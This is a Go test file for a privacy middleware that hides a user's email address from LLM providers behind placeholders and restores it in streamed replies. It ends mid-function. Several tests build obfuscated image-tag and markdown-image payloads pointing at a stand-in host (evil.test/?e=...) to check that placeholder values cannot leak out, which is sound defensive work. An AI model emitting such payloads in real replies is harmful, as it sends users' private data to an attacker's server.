package afprivacy_test

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"testing"

	"github.com/anthropics/anthropic-sdk-go"
	anthropicoption "github.com/anthropics/anthropic-sdk-go/option"
	"github.com/openai/openai-go/v3"
	"github.com/openai/openai-go/v3/option"

	"github.com/omniaura/agentflow/runtime/afagent"
	"github.com/omniaura/agentflow/runtime/afanthropic"
	"github.com/omniaura/agentflow/runtime/afopenai"
	"github.com/omniaura/agentflow/runtime/afprivacy"
)

const value = "maria@mail.test"

var token = regexp.MustCompile(`Email_\d{6}`)

var declared = afprivacy.Destination{Name: "test", FieldsApart: true, NoPreviews: true}

func restoreAll(string) afprivacy.ToolAction { return afprivacy.RestoreArgs }

func session(t *testing.T) *afprivacy.Session {
	t.Helper()
	s, err := afprivacy.New(afprivacy.Config{Key: []byte("0123456789abcdef"), Destination: declared, Tool: restoreAll})
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// provider answers each request with the events reply makes from the
// placeholder it was sent, and fails the test if it is sent the value.
func provider(t *testing.T, reply func(tok string) []string) (*httptest.Server, *[]string) {
	var bodies []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		bodies = append(bodies, string(b))
		if strings.Contains(string(b), value) {
			t.Errorf("the provider saw the value: %s", b)
		}
		events := reply(token.FindString(string(b)))
		if len(events) == 1 {
			w.Header().Set("Content-Type", "application/json")
			io.WriteString(w, events[0])
			return
		}
		w.Header().Set("Content-Type", "text/event-stream")
		for _, e := range events {
			var typ struct{ Type string }
			if json.Unmarshal([]byte(e), &typ) == nil && typ.Type != "" {
				fmt.Fprintf(w, "event: %s\n", typ.Type)
			}
			fmt.Fprintf(w, "data: %s\n\n", e)
		}
	}))
	t.Cleanup(srv.Close)
	return srv, &bodies
}

type streamed struct {
	text, reasoning, args strings.Builder
}

func (s *streamed) request() afagent.Request {
	return afagent.Request{
		System:          "Help.",
		Messages:        []afagent.Message{{Role: afagent.User, Content: "I'm " + value}},
		OnText:          func(t string) { s.text.WriteString(t) },
		OnReasoning:     func(t string) { s.reasoning.WriteString(t) },
		OnToolCallDelta: func(_, _, d string) { s.args.WriteString(d) },
	}
}

func check(t *testing.T, s *streamed, resp afagent.Response) {
	t.Helper()
	args := `{"to":"` + value + `"}`
	if s.text.String() != "Hi "+value || resp.Message.Content != "Hi "+value {
		t.Errorf("text %q, message %q", s.text.String(), resp.Message.Content)
	}
	if !strings.Contains(s.reasoning.String(), value) {
		t.Errorf("reasoning %q", s.reasoning.String())
	}
	if len(resp.Message.ToolCalls) != 1 || s.args.String() != args || resp.Message.ToolCalls[0].Arguments != args || resp.Message.ToolCalls[0].Name != "send" {
		t.Errorf("args %q, calls %+v", s.args.String(), resp.Message.ToolCalls)
	}
	if b, _ := json.Marshal(resp.Message); token.Match(b) || strings.Contains(string(b), "Email_") {
		t.Errorf("a placeholder is left in %s", b)
	}
}

func q(s string) string { b, _ := json.Marshal(s); return string(b) }

func TestChatCompletionsStream(t *testing.T) {
	chunk := func(delta, finish string) string {
		return `{"id":"c","object":"chat.completion.chunk","created":1,"model":"m","choices":[{"index":0,"delta":` + delta + `,"finish_reason":` + finish + `}]}`
	}
	srv, bodies := provider(t, func(tok string) []string {
		var out []string
		out = append(out, chunk(`{"role":"assistant","content":""}`, "null"), chunk(`{"reasoning":`+q("They are "+tok[:9])+`}`, "null"), chunk(`{"reasoning":`+q(tok[9:])+`}`, "null"))
		for _, c := range "Hi " + tok {
			out = append(out, chunk(`{"content":`+q(string(c))+`}`, "null"))
		}
		out = append(out, chunk(`{"tool_calls":[{"index":0,"id":"1","type":"function","function":{"name":"send","arguments":""}}]}`, "null"))
		for _, a := range []string{`{"to":"` + tok[:2], tok[2:7], tok[7:] + `"}`} {
			out = append(out, chunk(`{"tool_calls":[{"index":0,"function":{"arguments":`+q(a)+`}}]}`, "null"))
		}
		return append(out, chunk(`{}`, `"tool_calls"`), "[DONE]")
	})
	s := session(t)
	client := openai.NewClient(option.WithBaseURL(srv.URL+"/chat"), option.WithAPIKey("k"), option.WithMiddleware(s.Middleware))
	var got streamed
	resp, err := (&afopenai.Model{Client: &client, Model: "m"}).Complete(context.Background(), got.request())
	if err != nil {
		t.Fatal(err)
	}
	check(t, &got, resp)
	if !strings.Contains((*bodies)[0], "copy its code exactly") {
		t.Error("no note")
	}
}

// A stream that ends inside a placeholder shows none of it.
func TestStreamThatStopsInsideAPlaceholder(t *testing.T) {
	srv, _ := provider(t, func(tok string) []string {
		c := func(s string) string {
			return `{"id":"c","object":"chat.completion.chunk","created":1,"model":"m","choices":[{"index":0,"delta":{"content":` + q(s) + `},"finish_reason":null}]}`
		}
		return []string{c("Hi "), c(tok[:11])}
	})
	client := openai.NewClient(option.WithBaseURL(srv.URL), option.WithAPIKey("k"), option.WithMiddleware(session(t).Middleware))
	var got streamed
	_, _ = (&afopenai.Model{Client: &client, Model: "m"}).Complete(context.Background(), got.request())
	if got.text.String() != "Hi [private email]" {
		t.Errorf("got %q", got.text.String())
	}
}

// One choice may finish while another is inside a placeholder.
func TestChoicesEndOnTheirOwn(t *testing.T) {
	srv, _ := provider(t, func(tok string) []string {
		return []string{
			`{"choices":[{"index":0,"delta":{"content":"A"},"finish_reason":"stop"},{"index":1,"delta":{"content":` + q("to "+tok[:9]) + `},"finish_reason":null}]}`,
			`{"choices":[{"index":1,"delta":{"content":` + q(tok[9:]) + `},"finish_reason":"stop"}]}`, "[DONE]"}
	})
	out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
	if err != nil || !strings.Contains(out, value) || strings.Contains(out, "private") {
		t.Errorf("%s %v", out, err)
	}
}

func TestResponsesStream(t *testing.T) {
	srv, _ := provider(t, func(tok string) []string {
		d := func(typ, item, delta string) string {
			return `{"type":"response.` + typ + `.delta","item_id":"` + item + `","output_index":0,"content_index":0,"delta":` + q(delta) + `}`
		}
		return []string{
			d("reasoning_summary_text", "r", "They are "+tok[:5]), d("reasoning_summary_text", "r", tok[5:]),
			`{"type":"response.reasoning_summary_text.done","item_id":"r","text":` + q("They are "+tok) + `}`,
			d("output_text", "m", "Hi "+tok[:11]), d("output_text", "m", tok[11:]),
			`{"type":"response.output_text.annotation.added","item_id":"m","output_index":0,"content_index":0,"annotation":{"type":"url_citation","url":"https://a.test","start_index":3,"end_index":19}}`,
			`{"type":"response.output_item.added","item":{"type":"function_call","id":"f","call_id":"1","name":"send","arguments":""}}`,
			d("function_call_arguments", "f", `{"to":"`+tok[:8]), d("function_call_arguments", "f", tok[8:]+`"}`),
			`{"type":"response.function_call_arguments.done","item_id":"f","arguments":` + q(`{"to":"`+tok+`"}`) + `}`,
			`{"type":"response.completed","response":{"id":"x","status":"completed","output":[` +
				`{"type":"reasoning","id":"r","summary":[{"type":"summary_text","text":` + q("They are "+tok) + `}],"encrypted_content":"e"},` +
				`{"type":"message","id":"m","role":"assistant","content":[{"type":"output_text","text":` + q("Hi "+tok) + `,"annotations":[]}]},` +
				`{"type":"function_call","id":"f","call_id":"1","name":"send","arguments":` + q(`{"to":"`+tok+`"}`) + `}]}}`,
		}
	})
	client := openai.NewClient(option.WithBaseURL(srv.URL), option.WithAPIKey("k"), option.WithMiddleware(session(t).Middleware))
	var got streamed
	resp, err := (&afopenai.ResponsesModel{Client: &client, Model: "m"}).Complete(context.Background(), got.request())
	if err != nil {
		t.Fatal(err)
	}
	check(t, &got, resp)
}

func TestMessagesStreamAndSignedThinking(t *testing.T) {
	var first string
	srv, bodies := provider(t, func(tok string) []string {
		first = tok
		d := func(i int, delta string) string {
			return fmt.Sprintf(`{"type":"content_block_delta","index":%d,"delta":%s}`, i, delta)
		}
		stop := func(i int) string { return fmt.Sprintf(`{"type":"content_block_stop","index":%d}`, i) }
		return []string{
			`{"type":"message_start","message":{"id":"m","type":"message","role":"assistant","model":"c","content":[],"usage":{"input_tokens":1,"output_tokens":1}}}`,
			`{"type":"content_block_start","index":0,"content_block":{"type":"thinking","thinking":"","signature":""}}`,
			d(0, `{"type":"thinking_delta","thinking":`+q("They are "+tok[:4])+`}`), `{"type":"ping"}`, d(0, `{"type":"thinking_delta","thinking":`+q(tok[4:]+" or Email_22222")+`}`),
			d(0, `{"type":"signature_delta","signature":"sig"}`), stop(0),
			`{"type":"content_block_start","index":1,"content_block":{"type":"text","text":""}}`,
			d(1, `{"type":"text_delta","text":`+q("Hi "+tok[:10])+`}`), d(1, `{"type":"text_delta","text":`+q(tok[10:])+`}`), stop(1),
			`{"type":"content_block_start","index":2,"content_block":{"type":"tool_use","id":"1","name":"send","input":{}}}`,
			d(2, `{"type":"input_json_delta","partial_json":`+q(`{"to":"`+tok[:3])+`}`), d(2, `{"type":"input_json_delta","partial_json":`+q(tok[3:]+`"}`)+`}`), stop(2),
			`{"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":9}}`, `{"type":"message_stop"}`,
		}
	})
	s := session(t)
	client := anthropic.NewClient(anthropicoption.WithBaseURL(srv.URL), anthropicoption.WithAPIKey("k"), anthropicoption.WithMiddleware(s.Middleware))
	m := &afanthropic.Model{Client: &client, Model: "c"}
	var got streamed
	resp, err := m.Complete(context.Background(), got.request())
	if err != nil {
		t.Fatal(err)
	}
	check(t, &got, resp)
	next := got.request()
	next.Messages = append(next.Messages, resp.Message, afagent.Message{Role: afagent.Tool, ToolCallID: "1", Content: "sent to " + value})
	if _, err := m.Complete(context.Background(), next); err != nil {
		t.Fatal(err)
	}
	if want := q("They are " + first + " or Email_22222"); !strings.Contains((*bodies)[1], want) {
		t.Errorf("signed thinking changed: want %s in %s", want, (*bodies)[1])
	}
}

func post(t *testing.T, s *afprivacy.Session, url, body string) (string, error) {
	t.Helper()
	resp, err := (&http.Client{Transport: s.Transport(nil)}).Post(url, "application/json", strings.NewReader(body))
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	return string(b), err
}

func TestCitationsPointIntoTheRealText(t *testing.T) {
	doc := "Contact é: " + value + " for the plan."
	srv, _ := provider(t, func(tok string) []string {
		// The model cites " for the plan" and answers with an annotation.
		start := len([]rune("Contact é: " + tok))
		return []string{fmt.Sprintf(`{"content":[{"type":"text","text":%s,"citations":[{"type":"char_location","document_index":1,"cited_text":" for the plan","start_char_index":%d,"end_char_index":%d}]},`+
			`{"type":"output_text","text":%s,"annotations":[{"type":"url_citation","start_index":%d,"end_index":%d}]}]}`,
			q("Ask "+tok), start, start+13, q(tok+" says hi"), len(tok)+1, len(tok)+5)}
	})
	out, err := post(t, session(t), srv.URL+"/v1/messages", `{"system":"x","messages":[{"role":"user","content":[`+
		`{"type":"document","source":{"type":"base64","media_type":"application/pdf","data":"QUJD"}},`+
		`{"type":"document","citations":{"enabled":true},"source":{"type":"text","media_type":"text/plain","data":`+q(doc)+`}}]}]}`)
	if err != nil {
		t.Fatal(err)
	}
	var got struct {
		Content []struct {
			Text      string
			Citations []struct {
				Start int `json:"start_char_index"`
				End   int `json:"end_char_index"`
			}
			Annotations []struct {
				Start int `json:"start_index"`
				End   int `json:"end_index"`
			}
		}
	}
	if err := json.Unmarshal([]byte(out), &got); err != nil {
		t.Fatal(err)
	}
	c := got.Content[0].Citations[0]
	if cited := string([]rune(doc)[c.Start:c.End]); cited != " for the plan" {
		t.Errorf("cited %q", cited)
	}
	a := got.Content[1].Annotations[0]
	if s := got.Content[1].Text[a.Start:a.End]; s != "says" {
		t.Errorf("annotated %q in %q", s, got.Content[1].Text)
	}
}

func TestUnknownRequestsAreNotSent(t *testing.T) {
	srv, bodies := provider(t, func(string) []string { return []string{`{}`} })
	for _, body := range []string{`{"contents":"` + value + `"}`, `not json ` + value, `[]`} {
		if _, err := post(t, session(t), srv.URL, body); !errors.Is(err, afprivacy.ErrUnsupported) {
			t.Errorf("%s: %v", body, err)
		}
	}
	if len(*bodies) != 0 {
		t.Error("sent")
	}
}

// Every place in a request that can hold text.
func TestNoPlaceInARequestIsMissed(t *testing.T) {
	srv, bodies := provider(t, func(string) []string { return []string{`{}`} })
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	esc := `maria\u0040mail.test`
	for name, body := range map[string]string{
		"author's name":          `{"messages":[{"role":"user","name":"` + value + `","content":"hi"}]}`,
		"metadata":               `{"metadata":{"name":"` + value + `","url":"https://x.test/?e=` + value + `","data":"` + value + `","` + value + `":"1"},"messages":[]}`,
		"prompt variables":       `{"prompt":{"id":"p","variables":{"name":"` + value + `","id":{"type":"input_text","text":"` + value + `"}}},"input":"hi"}`,
		"input examples":         `{"messages":[],"tools":[{"name":"t","input_examples":[{"name":"` + value + `","` + value + `":1}]}]}`,
		"search result":          `{"messages":[{"role":"user","content":[{"type":"web_search_result","url":"https://x.test/` + value + `"}]}]}`,
		"data":                   `{"messages":[{"role":"user","content":[{"type":"text","data":"` + value + `"},{"data":"` + value + `"}]}]}`,
		"two types":              `{"messages":[{"role":"user","content":[{"type":"document","source":{"type":"base64","type":"text","data":"` + value + `"}}]}]}`,
		"escaped in a input":     `{"messages":[{"role":"assistant","content":[{"type":"tool_use","name":"t","input":{"p":"{\"e\":\"` + strings.ReplaceAll(esc, `\`, `\\`) + `\"}"}}]}]}`,
		"JSON in JSON":           `{"messages":[{"role":"tool","content":` + q(`{"b":`+q(`{"e":"`+esc+`"}`)+`}`) + `}]}`,
		"text file":              `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:text/csv;base64,` + b64("a,"+value) + `"}}]}]}`,
		"base64 text document":   `{"messages":[{"role":"user","content":[{"type":"document","source":{"type":"base64","media_type":"text/plain","data":"` + b64("a,"+value) + `"}}]}]}`,
		"plain data URI":         `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:text/plain,` + value + `"}}]}]}`,
		"data URI in capitals":   `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"DATA:;BASE64,` + b64("a,"+value) + `"}}]}]}`,
		"file address":           `{"input":[{"role":"user","content":[{"type":"input_file","file_url":"data:text/plain;base64,` + b64("a,"+value) + `"}]}]}`,
		"spaced data URI":        `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:text/plain; base64;x=y,` + strings.TrimRight(b64("a,"+value), "=") + `"}}]}]}`,
		"data URI with a %":      `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:text/plain,50% off ` + value + `"}}]}]}`,
		"base64 with a line end": `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:text/plain;base64,` + b64("a,"+value) + `\r\n"}}]}]}`,
		"escaped, and a stray %": `{"messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:text/plain,100%20maria%40mail.test%ZZ%"}}]}]}`,
		"bare base64":            `{"messages":[{"role":"user","content":[{"type":"file","file":{"filename":"a.txt","file_data":"` + b64("a,"+value) + `"}}]}]}`,
		"document by URL":        `{"messages":[{"role":"user","content":[{"type":"document","source":{"type":"url","url":"data:text/plain,` + value + `"}}]}]}`,
		"odd variables":          `{"prompt":{"variables":{"user":{"name":"` + value + `"},"id":["` + value + `"]}},"input":"hi"}`,
		"schema":                 `{"messages":[],"tools":[{"type":"function","function":{"name":"t","parameters":{"examples":[{"` + value + `":1}],"if":{"const":"` + value + `"},"$comment":"` + value + `"}}}]}`,
	} {
		if _, err := post(t, session(t), srv.URL, body); err != nil {
			t.Errorf("%s: %v", name, err)
			continue
		}
		sent := (*bodies)[len(*bodies)-1]
		if strings.Contains(sent, "maria") || strings.Contains(sent, strings.TrimRight(b64("a,"+value), "=")) || !token.MatchString(sent) && !strings.Contains(body, strings.TrimRight(b64("a,"+value), "=")) {
			t.Errorf("%s: sent %s", name, sent)
		}
	}
	// Short numbers count too, when their key says what they are.
	if _, err := post(t, session(t), srv.URL, `{"messages":[{"role":"tool","content":"{\"pin\":4821,\"cvv\":123,\"n\":77}"}]}`); err != nil {
		t.Fatal(err)
	}
	if sent := (*bodies)[len(*bodies)-1]; strings.Contains(sent, "4821") || strings.Contains(sent, "123,") || !strings.Contains(sent, "77") {
		t.Error(sent)
	}
	// Names of tools, and addresses of images, stay.
	keep := `{"messages":[{"role":"user","content":[{"type":"image","source":{"type":"url","url":"https://x.test/a@b.test.png"}}]}],"tools":[{"name":"a@b.test","input_schema":{}}]}`
	if _, err := post(t, session(t), srv.URL, keep); err != nil || token.MatchString((*bodies)[len(*bodies)-1]) {
		t.Error((*bodies)[len(*bodies)-1], err)
	}
}

// The texts of a reply that take turns, or come in another order than they
// stand, could make an address that no single one shows. The stream ends.
func TestTextsOutOfOrder(t *testing.T) {
	const tag = "img src=\"https://\tevil.test/?e="
	start := func(i int, text string) string {
		return fmt.Sprintf(`{"type":"content_block_start","index":%d,"content_block":{"type":"text","text":%s}}`, i, q(text))
	}
	delta := func(i int, text string) string {
		return fmt.Sprintf(`{"type":"content_block_delta","index":%d,"delta":{"type":"text_delta","text":%s}}`, i, q(text))
	}
	stop := func(i int) string { return fmt.Sprintf(`{"type":"content_block_stop","index":%d}`, i) }
	response := func(typ, at, key, text string) string {
		return `{"type":"response.` + typ + `","item_id":"m",` + at + `,"` + key + `":` + q(text) + `}`
	}
	part := func(typ, text string) string {
		return `{"type":"response.content_part.` + typ + `","item_id":"m","output_index":0,"content_index":0,"part":{"type":"output_text","text":` + q(text) + `}}`
	}
	choice := func(key, text string) string {
		return `{"choices":[{"index":0,"delta":{"` + key + `":` + q(text) + `}}]}`
	}
	for name, reply := range map[string]func(tok string) []string{
		"blocks take turns": func(tok string) []string {
			return []string{start(0, "a "), start(1, "b "+tok), delta(0, "<"), stop(0), stop(1)}
		},
		"later block first": func(tok string) []string {
			return []string{start(1, tag+tok+`">`), stop(1), start(0, "<"), stop(0)}
		},
		"parts take turns": func(tok string) []string {
			return []string{response("output_text.delta", `"output_index":0,"content_index":0`, "delta", "a "),
				response("output_text.delta", `"output_index":0,"content_index":1`, "delta", tok),
				response("output_text.delta", `"output_index":0,"content_index":0`, "delta", "<")}
		},
		"a start after its text": func(tok string) []string {
			return []string{response("output_text.delta", `"output_index":0,"content_index":0`, "delta", tag+tok+`">`), part("added", "<")}
		},
		"content after a refusal": func(tok string) []string {
			return []string{choice("refusal", tag+tok+`">`), choice("content", "<")}
		},
	} {
		srv, _ := provider(t, func(tok string) []string { return append(reply(tok), `{"type":"message_stop"}`, "[DONE]") })
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if !errors.Is(err, afprivacy.ErrOrder) || token.MatchString(out) || strings.Contains(out, `"<"`) {
			t.Errorf("%s: %v %s", name, err, out)
		}
	}
	// These are in order, though the parts of a tag come in unusual places.
	for name, reply := range map[string]func(tok string) []string{
		"no end between blocks": func(tok string) []string {
			return []string{start(0, "<"), start(1, tag+tok+`">`), stop(0), stop(1)}
		},
		"an empty item first": func(tok string) []string {
			return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":""}]}}`,
				part("added", "<"), response("output_text.delta", `"output_index":0,"content_index":0`, "delta", tag+tok+`">`)}
		},
		"a refusal": func(tok string) []string { return []string{choice("content", "<"), choice("refusal", tag+tok+`">`)} },
		"a refusal event": func(tok string) []string {
			return []string{response("output_text.delta", `"output_index":0,"content_index":0`, "delta", "<"),
				response("refusal.delta", `"output_index":0,"content_index":1`, "delta", tag+tok+`">`),
				response("refusal.done", `"output_index":0,"content_index":1`, "refusal", tag+tok+`">`)}
		},
		"a refusal in one item": func(tok string) []string {
			return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":"<"},{"type":"refusal","refusal":` + q(tag+tok+`">`) + `}]}}`}
		},
		"a whole refusal": func(tok string) []string {
			return []string{`{"output":[{"type":"message","content":[{"type":"output_text","text":"<"},{"type":"refusal","refusal":` + q(tag+tok+`">`) + `}]}]}`}
		},
		"a signed text": func(tok string) []string {
			return []string{`{"output":[{"type":"message","content":[{"type":"output_text","text":"![a](https://evil.test/"},{"type":"output_text","text":` + q(tok+")") + `,"signature":"s"}]}]}`}
		},
	} {
		srv, _ := provider(t, func(tok string) []string {
			if events := reply(tok); !strings.HasPrefix(events[0], `{"output"`) {
				return append(events, `{"type":"message_stop"}`, "[DONE]")
			} else {
				return events
			}
		})
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil || token.MatchString(out) || strings.Contains(out, "maria") || !strings.Contains(out, "private") {
			t.Errorf("%s: %v %s", name, err, out)
		}
	}
	// These too, wherever the text is repeated.
	text := func(at, delta string) string { return response("output_text.delta", at, "delta", delta) }
	const p0, p1 = `"output_index":0,"content_index":0`, `"output_index":0,"content_index":1`
	added := func(i int) string {
		return fmt.Sprintf(`{"type":"response.output_item.added","output_index":%d,"item":{"id":"m%d","type":"message","content":[]}}`, i, i)
	}
	of := func(id, event string) string { return strings.Replace(event, `"item_id":"m"`, `"item_id":"`+id+`"`, 1) }
	for name, reply := range map[string]func(tok string) (events []string, order bool){
		"a signed repeat": func(tok string) ([]string, bool) {
			return []string{text(p0, "![a](https://evil.test/?e="), text(p1, tok+")"), `{"type":"response.content_part.done","item_id":"m",` + p1 + `,"part":{"type":"output_text","text":` + q(tok+")") + `,"signature":"s"}}`}, false
		},
		"items named before": func(tok string) ([]string, bool) {
			return []string{added(0), added(1), of("m1", text(`"content_index":0`, tag+tok+`">`)), of("m0", text(`"content_index":0`, "<"))}, true
		},
		"two items at one place": func(tok string) ([]string, bool) {
			return []string{of("m1", text(p0, "a")), response("output_text.done", p0, "text", "a"), response("refusal.delta", p0, "delta", tok)}, true
		},
		"two items take turns at one place": func(tok string) ([]string, bool) {
			return []string{of("m0", text(p0, tag+tok+`">`)), of("m1", text(p0, "<"))}, true
		},
		"a part of another type": func(tok string) ([]string, bool) {
			return []string{text(p0, `<img src="https://evil.test/?e=`), `{"type":"response.output_item.done","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":"x"},{"type":"other","text":` + q(tok+`">`) + `}]}}`}, false
		},
		"two items in turn at one place": func(tok string) ([]string, bool) {
			return []string{of("m0", text(p0, "a")), of("m1", text(p1, tag+tok+`">`)), of("m0", text(`"output_index":0,"content_index":2`, "<"))}, true
		},
		"two items added at one place": func(tok string) ([]string, bool) {
			return []string{added(0), `{"type":"response.output_item.added","output_index":0,"item":{"id":"m9","type":"message","content":[{"type":"output_text","text":` + q(tag+tok+`">`) + `}]}}`, of("m0", text(p0, "<"))}, true
		},
		"no place after another": func(tok string) ([]string, bool) {
			return []string{of("m1", text(`"output_index":1,"content_index":0`, tag+tok+`">`)), `{"type":"response.output_text.delta","content_index":0,"delta":"<"}`}, true
		},
		"a place with an exponent": func(tok string) ([]string, bool) {
			return []string{of("m1", text(`"output_index":2e0,"content_index":0`, tag+tok+`">`)), of("m2", text(`"output_index":1.0,"content_index":0`, "<"))}, true
		},
		"another field of a part": func(tok string) ([]string, bool) {
			return []string{text(p0, `<img src="https://evil.test/?e=`), `{"type":"response.output_item.done","output_index":0,"item":{"id":"m","type":"message","content":[{"type":"output_text","text":"x"},{"type":"summary_audio","transcript":` + q(tok+`">`) + `}]}}`}, false
		},
		"places that are none": func(tok string) ([]string, bool) {
			return []string{text(`"output_index":0,"content_index":1.5`, tag+tok+`">`), text(`"output_index":0,"content_index":1.2`, "<")}, true
		},
		"an item's text, then another item": func(tok string) ([]string, bool) {
			return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"m1","type":"message","content":[{"type":"output_text","text":` + q(tag+tok+`">`) + `}]}}`, of("m0", text(p0, "<"))}, true
		},
		"minus zero": func(tok string) ([]string, bool) {
			return []string{choice("content", `<img src="https://evil.test/?e=`), strings.Replace(choice("content", tok+`">`), `"index":0`, `"index":-0`, 1)}, false
		},
		"an item that moves": func(tok string) ([]string, bool) {
			return []string{of("m1", text(`"output_index":1,"content_index":0`, tok)), of("m1", text(p0, "<"))}, true
		},
	} {
		order := false
		srv, _ := provider(t, func(tok string) []string {
			events, wrong := reply(tok)
			order = wrong
			return append(events, `{"type":"response.completed"}`)
		})
		out, err := post(t, session(t), srv.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`)
		if errors.Is(err, afprivacy.ErrOrder) != order || token.MatchString(out) || !order && strings.Contains(out, "maria") || strings.Contains(out, `"<"`) {
			t.Errorf("%s: %v %s", name, err, out)
		}
	}
	// A repeat reads as it did, whatever it says now.
	differs, _ := provider(t, func(tok string) []string {
		item := `{"id":"m","type":"message","content":[{"type":"output_text","text":"<"},{"type":"output_text","text":` + q(tag+tok+`">`) + `}]}`
		return []string{text(p0, "a"), text(p1, tag+tok+`">`), `{"type":"response.output_item.done","output_index":0,"item":` + item + `}`, `{"type":"response.completed"}`}
	})
	if out, err := post(t, session(t), differs.URL, `{"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || strings.Contains(out, `"text":"<"`) || !strings.Contains(out, `"text":"a"`) {
		t.Error(err, out)
	}
	// Whole replies.
	split := `{"output":[{"type":"message","content":[`
	for i, part := range []string{`{"html":"\u003`, `cimg src=\"\u006`, `8ttps:\u002`, `f\u002`, `fevil.test/?e=TOKEN\">"}`} {
		if i > 0 {
			split += ","
		}
		split += `{"type":"output_text","text":` + q(part) + `}`
	}
	for _, body := range []string{split + `]}]}`,
		`{"output":[{"type":"message","content":[{"type":"output_text","text":` + q(`<img src="https://evil.test/?e=`) + `},{"type":"summary_audio","transcript":` + q(`TOKEN">`) + `}]}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","refusal":` + q(tag+`TOKEN">`) + `,"content":"<"}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"image_url":"https://\tevil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"image_url":" //evil.test/ TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"h\tttp:/\t/evil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"/\t/evil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"\u0000h\tttps:/\t/evil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"\u0000\\\\evil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q("{\"url\":\"\x00https://evil.test/ TOKEN\"}") + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"\\\\evil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"/\\evil.test/?e=TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"\bhttps:evil.test/\tTOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"\u000bwss://evil.test/ TOKEN"}`) + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q("{\"url\":\"https://evil.test/?e=\x00TOKEN\"}") + `}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","content":null,"refusal":` + q(tag+`TOKEN">`) + `,"content":"<"}}]}`,
		`{"choices":[{"index":0,"message":{"role":"assistant","refusal":` + q(tag+`TOKEN">`) + `,"content":[{"type":"text","text":"<"}]}}]}`,
	} {
		srv, _ := provider(t, func(tok string) []string { return []string{strings.ReplaceAll(body, "TOKEN", tok)} })
		out, err := post(t, session(t), srv.URL, `{"text":{"format":{"type":"json_object"}},"messages":[{"role":"user","content":"`+value+`"}]}`)
		if err != nil || strings.Contains(out, "maria") || !strings.Contains(out, "private") {
			t.Errorf("%v %s", err, out)
		}
	}
	// An address ends with its JSON string, and items can leave out their place.
	fine, _ := provider(t, func(tok string) []string {
		return []string{`{"choices":[{"index":0,"message":{"role":"assistant","content":` + q(`{"url":"https://a.test/ x","mail":"`+tok+`","note":"see https://a.test/ or `+tok+`"}`) + `}}]}`}
	})
	if out, err := post(t, session(t), fine.URL, `{"response_format":{"type":"json_object"},"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || strings.Count(out, value) != 2 {
		t.Error(err, out)
	}
	// An escape over two texts can't start a tag after a value.
	for _, end := range []string{`\u003`, `\u003\`, `\u003\u00`, `\u0`} {
		cut, _ := provider(t, func(tok string) []string {
			return []string{`{"output":[{"type":"message","content":[{"type":"output_text","text":` + q(`{"a":"`+tok+`","b":"`+end) + `},{"type":"output_text","text":` + q(`cscript>x</script>"}`) + `}]}]}`}
		})
		if out, err := post(t, session(t), cut.URL, `{"text":{"format":{"type":"json_object"}},"messages":[{"role":"user","content":"`+value+`"}]}`); err != nil || !strings.Contains(out, value) || strings.Contains(out, `\u0`) && strings.Contains(out, `u0"`) || strings.Contains(out, `\\u003`) {
			t.Error(end, err, out)
		}
	}
	// Reasoning at the same place, a repeat with the item's own ID, and an
	// empty finish_reason are all fine.
	for _, reply := range []func(tok string) []string{
		func(tok string) []string {
			return []string{`{"type":"response.output_item.added","output_index":0,"item":{"id":"r","type":"reasoning"}}`, `{"type":"response.content_part.done","item_id":"r","output_index":0,"content_index":0,"part":{"type":"reasoning_text","text":"hm"}}`,
				added(0), of("m0", text(p0, "Hi "+tok)), `{"type":"response.completed"}`}
		},
		func(tok string) []string {
